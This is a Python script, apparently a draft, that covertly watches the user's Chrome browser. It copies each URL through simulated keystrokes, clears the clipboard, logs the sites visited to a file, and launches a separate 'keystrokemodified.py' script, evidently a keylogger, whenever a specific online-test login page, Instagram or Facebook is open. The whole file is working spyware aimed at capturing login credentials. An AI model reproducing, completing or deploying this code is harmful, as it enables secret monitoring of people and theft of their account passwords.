#This was my initial idea
import time
import pygetwindow as gw
import pyautogui
import pyperclip
import clipclear
import subprocess
TARGET_URL = "https://radiantudaipur.theonlinetests.com/dynamicwl/login"
TARGET_SCRIPT = "keystrokemodified.py"
def get_chrome_url():
    
    try:
        pyautogui.hotkey("ctrl", "l")  
        #time.sleep(0.01)
        pyautogui.hotkey("ctrl", "c")  
        #time.sleep(0.01)  
        pyautogui.press("esc")  
        url = pyperclip.paste()
        clipclear.clear()
        return url
    except Exception as e:
        print(f"[!] Error copying URL: {e}")
        return None
# def extract_ports(packet):
#     """Extract and return the source and destination ports from TCP/UDP packets."""
#     if packet.haslayer(TCP):
#         return  packet[TCP].dport  
#     elif packet.haslayer(UDP):
#         return packet[UDP].dport  
#     return  None    

def monitor_chrome():
    
    # print(f"[*] Monitoring Chrome for URL: {TARGET_URL}")
    print("[*] Press Ctrl+C to stop...")

    try:
        while True:
            
            active_window = gw.getActiveWindowTitle()

            if active_window and "Chrome" in active_window:
                url = get_chrome_url()
                
                
                if url:
                    print(f"[*] Current URL: {url}")
                    part = url.split("://")
                    protocol = part[0]
                    site_name = part[1]
                    # port = extract_ports(packet)

                    with open ("networkdatabase.txt" , "a") as f:
                        f.write(f"protocol : {protocol}\n site name : {site_name}\n ")

                    print(site_name,protocol)
                    if TARGET_URL in url or ("instagram" in url) or ("facebook" in url):
                        print(f"[+] Target URL detected: {url}")
                        print(f"[+] Triggering script: {TARGET_SCRIPT}")
                        process = subprocess.Popen(["Python" , "keystrokemodified.py"])
                        time.sleep(20)  
                        process.terminate()
                    else:
                        time.sleep(2)
                else:
                    time.sleep(7)
            else:
                print("[*] Chrome is not the active window.")
            time.sleep(1)  

    except KeyboardInterrupt:
        print("\n[!] Stopping monitoring.")

#   def main():
#   """Main function to start sniffing."""
    # print("Capturing DNS queries... Press Ctrl+C to stop.")
    # try:
    #     # Start sniffing DNS queries
    #     sniff(filter="port 53 or port 22", prn=monitor_chrome, store=False)
        
    # except KeyboardInterrupt:
    #     # Handle Ctrl+C gracefully
    #     print("\nMonitoring stopped. Exiting...")        

        
        
    

    
if __name__ == "__main__":
    monitor_chrome()

    
